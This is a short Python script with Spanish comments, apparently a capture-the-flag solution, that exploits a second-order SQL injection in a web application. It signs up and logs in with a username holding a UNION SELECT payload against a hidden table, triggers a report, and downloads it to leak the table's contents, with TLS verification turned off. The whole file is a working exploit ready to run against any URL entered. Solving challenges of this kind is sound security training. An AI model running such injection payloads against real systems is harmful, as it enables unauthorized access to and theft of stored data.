import requests
import urllib3
import time

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = input("Ingresar la URL de la instancia: ").rstrip("/") + "/"
payload = "' UNION SELECT *,NULL FROM aDNyM19uMF9mMTRn--"

s = requests.Session()
s.verify = False

s.post(URL+"signup", data={
    "username": payload,
    "email": "prueba@test.com",
    "password": "prueba",
}, allow_redirects=False)

login = s.post(URL+"login", data={
    "username": payload,
    "password": "prueba",
}, allow_redirects=False)
if login.status_code == 302:
    print("Cuenta creada y sesión iniciada")

s.post(URL+"generate_report", allow_redirects=False)

time.sleep(10) #Espera de 10 segundos que pide el servidor en el reto

reporte = s.get(URL + "download_report/1")
print(reporte.text)